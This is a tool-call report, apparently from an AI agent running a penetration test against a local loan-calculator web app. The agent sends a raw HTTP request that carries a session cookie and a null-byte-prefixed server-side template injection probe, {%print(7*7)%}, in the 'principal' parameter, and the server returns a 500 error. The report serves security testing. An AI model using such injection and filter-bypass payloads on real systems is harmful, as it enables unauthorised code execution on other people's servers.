# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-22
- **Identifier**: null_byte_principal_ssti_bypas
- **Call ID**: 3JDc0TY65ndcfWK8o1LIuyqLgT9

## Parameters

Parameter generation took **12.54s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","identifier":"null_byte_principal_ssti_bypass_test","params":{"url":"http://127.0.0.1:32848/total_loan_payments","method":"GET","headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","keyword":"loan_principal","redirect-times":0,"show-request":"yes","timeout":10}}

<|TOOL_PARAM_packet_42HqT|>
GET /total_loan_payments?principal=%00%7B%25print%287*7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI

<|TOOL_PARAM_packet_END_42HqT|>
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
packet: |
    GET /total_loan_payments?principal=%00%7B%25print%287*7%29%25%7D&payment=212.47&term=60 HTTP/1.1
    Host: 127.0.0.1:32848
    User-Agent: Mozilla/5.0
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32848/total_loan_payments?principal=%00%7B%25print%287*7%29%25%7D&payment=212.47&term=60 (https=false)
[info] request packet (219 bytes):
GET /total_loan_payments?principal=%00%7B%25print%287*7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 114ns, connect: 278.158µs, server: 10.982695ms, total: 12.222434ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:219] saved to /home/djx/yakit-projects/temp/http-request-1635382924.txt
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-672874138.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 07:41:21 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: loan_principal
``````````

## STDERR

(empty)
